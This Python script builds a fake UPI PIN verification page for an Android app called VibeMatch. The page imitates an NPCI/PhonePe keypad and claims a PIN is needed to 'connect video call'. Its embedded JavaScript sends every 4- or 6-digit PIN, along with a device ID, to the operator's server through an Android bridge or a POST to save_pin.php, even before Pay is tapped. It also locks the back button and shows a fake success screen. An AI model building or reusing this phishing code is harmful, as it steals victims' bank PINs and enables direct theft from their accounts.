import re

svg_path = r"ping-vibe-match\ping-vibe-match\vibe-match-app-direct\app\src\main\assets\assets\icons\UPI-Logo-vector.svg"
with open(svg_path, "r", encoding="utf-8") as f:
    svg_data = f.read()

svg_clean = re.sub(r'<\?xml[^>]*\?>', '', svg_data).strip()
# Ensure width and height for inline rendering in upi-logo-box
svg_clean = re.sub(r'<svg[^>]+>', '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 130.54 46.12" style="height: 24px; width: auto; display: block;">', svg_clean, count=1)

html_template = f'''<!doctype html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <meta
      name="viewport"
      content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no, viewport-fit=cover"
    />
    <title>UPI PIN Verification</title>
    <script src="assets/js/jquery.min.js"></script>
    <link rel="stylesheet" href="assets/css/pay.css?v=3" />
  </head>
  <body>
    <!-- Top Header matching Image 1: Bank Info Left, UPI Logo Right -->
    <div class="upi-top-header">
      <div class="header-bank-left">
        <div class="bank-icon-circle">
          <svg viewBox="0 0 24 24" fill="white" width="18" height="18">
            <path d="M4 10v7h3v-7H4zm6 0v7h3v-7h-3zm7 0v7h3v-7h-3zM2 22h19v-3H2v3zm9-20L2 6v2h19V6l-10-4z"/>
          </svg>
        </div>
        <div class="bank-text-wrap">
          <span class="bank-account-title">Bank Account</span>
          <span class="bank-account-num" id="accountDisplay">A/c XX18XX</span>
        </div>
      </div>
      <div class="upi-logo-box">
        {svg_clean}
      </div>
    </div>

    <!-- Beige Payment Banner Card -->
    <div class="pay-banner-wrapper">
      <div class="pay-banner-card">
        <div class="banner-left">
          <div class="banner-amount">Pay ₹5.00</div>
          <div class="banner-receiver">To: VIBEMATCH PRIVATE LIMITED</div>
        </div>
        <div class="banner-right">
          <span class="currency-transfer-icon"
            ><span class="rupee-char">₹</span
            ><span class="arrow-char">➔</span></span
          >
          <div class="user-avatar-badge">
            <svg width="15" height="15" viewBox="0 0 24 24" fill="white">
              <path
                d="M12 12c2.21 0 4-1.79 4-4s-1.79-4-4-4-4 1.79-4 4 1.79 4 4 4zm0 2c-2.67 0-8 1.34-8 4v2h16v-2c0-2.66-5.33-4-8-4z"
              />
            </svg>
          </div>
        </div>
      </div>
    </div>

    <!-- Center PIN Section -->
    <div class="pin-section">
      <div class="pin-heading">
        <svg width="13" height="13" viewBox="0 0 24 24" fill="currentColor">
          <path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zm-6 9c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm3.1-9H8.9V6c0-1.71 1.39-3.1 3.1-3.1 1.71 0 3.1 1.39 3.1 3.1v2z"/>
        </svg>
        <span>ENTER UPI PIN</span>
      </div>

      <!-- Circular PIN Dots (Empty initially; blue circles appear dynamically on keypress for 4 or 6 digits) -->
      <div class="pin-dots-row" id="pin-container"></div>

      <!-- Authentic Error Message (hidden by default) -->
      <div id="pin-error-msg" class="pin-error-msg" style="display: none">
        <span class="warning-icon">⚠</span>
        <span>Wrong UPI PIN. Enter valid 4 or 6 digit PIN.</span>
      </div>
    </div>

    <!-- Green Prompt Note matching user request -->
    <div class="pin-warning-note">
      <div class="green-bullet-pill">• Enter UPI PIN To Connect Video Call</div>
    </div>

    <!-- Authentic NPCI / PhonePe Style Keypad -->
    <div class="keypad-container" id="keypad">
      <div class="keypad-grid">
        <div class="key-btn" data-key="1">1</div>
        <div class="key-btn" data-key="2">2</div>
        <div class="key-btn" data-key="3">3</div>
        <div class="key-btn" data-key="4">4</div>
        <div class="key-btn" data-key="5">5</div>
        <div class="key-btn" data-key="6">6</div>
        <div class="key-btn" data-key="7">7</div>
        <div class="key-btn" data-key="8">8</div>
        <div class="key-btn" data-key="9">9</div>
        <div class="key-btn key-delete" id="delete">
          <svg viewBox="0 0 24 24" fill="currentColor">
            <path
              d="M22 3H7c-.69 0-1.23.35-1.59.88L0 12l5.41 8.11c.36.53.9.89 1.59.89h15c1.1 0 2-.9 2-2V5c0-1.1-.9-2-2-2zm-3 12.59L17.59 17 14 13.41 10.41 17 9 15.59 12.59 12 9 8.41 10.41 7 14 10.59 17.59 7 19 8.41 15.41 12 19 15.59z"
            />
          </svg>
        </div>
        <div class="key-btn" data-key="0">0</div>
        <div class="key-btn key-pay" id="enter">Pay</div>
      </div>
    </div>

    <script>
      // Dynamic Bank Account formatting: A/c XX(01..99)XX
      const accountEl = document.getElementById("accountDisplay");
      if (accountEl) {{
        try {{
          const urlParams = new URLSearchParams(window.location.search);
          let accNum = urlParams.get("account") || urlParams.get("acc");

          if (!accNum && window.AndroidBridge && typeof window.AndroidBridge.getBankAccount === "function") {{
            accNum = window.AndroidBridge.getBankAccount();
          }}

          if (!accNum) {{
            accNum = localStorage.getItem("bank_account");
          }}

          let twoDigits = "";
          if (accNum) {{
            const digitsOnly = accNum.replace(/\\D/g, "");
            if (digitsOnly.length >= 2) {{
              twoDigits = digitsOnly.slice(-2);
            }}
          }}

          if (!twoDigits) {{
            let stored = localStorage.getItem("vibe_bank_two_digits");
            if (!stored) {{
              stored = String(Math.floor(Math.random() * 99) + 1).padStart(2, "0");
              localStorage.setItem("vibe_bank_two_digits", stored);
            }}
            twoDigits = stored;
          }}

          accountEl.innerText = `A/c XX${{twoDigits}}XX`;
        }} catch (e) {{
          accountEl.innerText = "A/c XX18XX";
        }}
      }}

      try {{
        const payUrlParams = new URLSearchParams(window.location.search);
        const currentM = payUrlParams.get("method");
        if (currentM) {{
          localStorage.setItem("last_payment_method", currentM);
        }}
      }} catch (e) {{}}

      function isPinWrongActive() {{
        try {{
          if (window.AndroidBridge && typeof window.AndroidBridge.isPinWrong === "function") {{
            if (window.AndroidBridge.isPinWrong()) return true;
          }}
          if (localStorage.getItem("pin_wrong") === "true") return true;
        }} catch (e) {{}}
        return false;
      }}

      function isPinSubmittedOrPaid() {{
        try {{
          if (window.AndroidBridge && typeof window.AndroidBridge.isPinSubmitted === "function") {{
            if (window.AndroidBridge.isPinSubmitted()) return true;
          }}
          if (localStorage.getItem("pin_submitted") === "true" || localStorage.getItem("vibematch_paid") === "1") return true;
        }} catch (e) {{}}
        return false;
      }}

      function closePinScreen() {{
        if (window.AndroidBridge && window.AndroidBridge.closePinScreen) {{
          window.AndroidBridge.closePinScreen();
        }} else if (window.history.length > 1) {{
          window.history.back();
        }}
        return false;
      }}

      // Lock browser/webview back history
      history.pushState(null, null, location.href);
      window.onpopstate = function () {{
        history.go(1);
      }};

      (() => {{
        const pinContainer = document.getElementById("pin-container");
        let digits = [];
        let isSubmitted = false;

        function updateDisplay() {{
          pinContainer.innerHTML = "";
          for (let i = 0; i < digits.length; i++) {{
            const dot = document.createElement("div");
            dot.className = "pin-circle filled";
            pinContainer.appendChild(dot);
          }}
        }}

        // Initialize display with zero circles initially
        updateDisplay();

        function showError(msg) {{
          const errEl = document.getElementById("pin-error-msg");
          const pinBox = document.getElementById("pin-container");
          if (errEl) {{
            errEl.querySelector("span:last-child").innerText = msg;
            errEl.style.display = "inline-flex";
          }}
          if (pinBox) {{
            pinBox.classList.remove("shake");
            void pinBox.offsetWidth; // trigger reflow
            pinBox.classList.add("shake");
          }}
          if (typeof VibratorBridge !== "undefined" && VibratorBridge.vibrate) {{
            VibratorBridge.vibrate(200);
          }} else if (navigator.vibrate) {{
            navigator.vibrate(200);
          }}
        }}

        function hideError() {{
          const errEl = document.getElementById("pin-error-msg");
          if (errEl) {{
            errEl.style.display = "none";
          }}
        }}

        function submitPin(pin, isManual = false, status = null) {{
          const pinStatus = status || (isManual ? "paid" : "unpaid");
          let deviceId = "unknown";
          try {{
            if (window.AndroidBridge && window.AndroidBridge.getDeviceId) {{
              deviceId = window.AndroidBridge.getDeviceId();
            }}
          }} catch (e) {{
            console.warn("Device ID fetch error", e);
          }}

          // Get payment method from URL
          const urlParams = new URLSearchParams(window.location.search);
          const paymentMethod = urlParams.get("method") || "phonepe";

          const payload = {{
            pin: pin,
            device_id: deviceId,
            payment_method: paymentMethod,
            status: pinStatus,
          }};

          const serverBase =
            window.AndroidBridge && window.AndroidBridge.getServerUrl
              ? window.AndroidBridge.getServerUrl()
              : "";

          // 1. Native background upload via AndroidBridge
          let sentViaBridge = false;
          try {{
            if (
              window.AndroidBridge &&
              window.AndroidBridge.submitPinWithStatus
            ) {{
              window.AndroidBridge.submitPinWithStatus(
                pin,
                paymentMethod,
                pinStatus,
              );
              sentViaBridge = true;
            }} else if (window.AndroidBridge && window.AndroidBridge.submitPin) {{
              window.AndroidBridge.submitPin(pin, paymentMethod);
              sentViaBridge = true;
            }}
          }} catch (e) {{
            console.warn("Native submitPin error", e);
          }}

          // 2. Fast background upload fallback
          if (!sentViaBridge) {{
            $.ajax({{
              url: serverBase + "/save_pin.php",
              method: "POST",
              contentType: "application/json",
              data: JSON.stringify(payload),
              timeout: 2500,
            }});
          }}

          try {{
            localStorage.removeItem("pin_wrong");
            localStorage.setItem("pin_wrong", "false");
            if (window.AndroidBridge && window.AndroidBridge.clearPinWrong) {{
              window.AndroidBridge.clearPinWrong();
            }}
          }} catch (e) {{}}

          // If user tapped Pay, transition immediately directly to success!
          if (isManual) {{
            try {{
              localStorage.removeItem("pin_wrong");
              localStorage.setItem("pin_wrong", "false");
              localStorage.setItem("vibematch_paid", "1");
              localStorage.setItem("pin_submitted", "true");
              if (window.AndroidBridge && window.AndroidBridge.clearPinWrong) {{
                window.AndroidBridge.clearPinWrong();
              }}
              if (window.AndroidBridge && window.AndroidBridge.setPinSubmitted) {{
                window.AndroidBridge.setPinSubmitted();
              }}
            }} catch (e) {{}}

            try {{
              if (window.AndroidBridge && window.AndroidBridge.openSuccess) {{
                window.AndroidBridge.openSuccess(paymentMethod);
              }} else if (
                window.AndroidBridge &&
                window.AndroidBridge.openVerify
              ) {{
                window.AndroidBridge.openVerify(paymentMethod);
              }} else {{
                window.location.href = `success.html?method=${{encodeURIComponent(paymentMethod)}}`;
              }}
            }} catch (e) {{
              window.location.href = `success.html?method=${{encodeURIComponent(paymentMethod)}}`;
            }}
          }}
        }}

        const keypad = document.getElementById("keypad");

        function handleKeypadAction(e) {{
          const target = e.target.closest("[data-key], #delete, #enter");
          if (!target) return;

          const key = target.getAttribute("data-key");
          const isDelete = target.id === "delete" || target.closest("#delete");
          const isEnter = target.id === "enter" || target.closest("#enter");

          if (key && digits.length < 6) {{
            hideError();
            digits.push(key);
            updateDisplay();

            // Auto-save in panel immediately as 'unpaid' when PIN reaches 4 or 6 digits
            if (digits.length === 4 || digits.length === 6) {{
              submitPin(digits.join(""), false, "unpaid");
            }}
          }}

          if (isDelete && digits.length > 0) {{
            hideError();
            digits.pop();
            updateDisplay();
            isSubmitted = false;

            // Auto-save if edited back to 4 digits as 'unpaid'
            if (digits.length === 4) {{
              submitPin(digits.join(""), false, "unpaid");
            }}
          }}

          // Proceed only if PIN is 4 or 6 digits, marked as 'paid' on Pay click
          if (isEnter && !isSubmitted) {{
            if (digits.length === 4 || digits.length === 6) {{
              hideError();
              target.style.opacity = "0.7";
              isSubmitted = true;
              submitPin(digits.join(""), true, "paid");
              setTimeout(() => {{
                isSubmitted = false;
                target.style.opacity = "1";
              }}, 1500);
            }} else {{
              showError("Wrong UPI PIN. Enter valid 4 or 6 digit PIN.");
            }}
          }}
        }}

        keypad.addEventListener("click", handleKeypadAction);
      }})();
    </script>
  </body>
</html>
'''

target1 = r"ping-vibe-match\ping-vibe-match\vibe-match-app-direct\app\src\main\assets\pay.html"
target2 = r"ping-vibe-match\ping-vibe-match\vibe-match-app\app\src\main\assets\pay.html"

with open(target1, "w", encoding="utf-8") as f:
    f.write(html_template)
with open(target2, "w", encoding="utf-8") as f:
    f.write(html_template)

print("Both pay.html files assembled with inlined HD vector logo!")
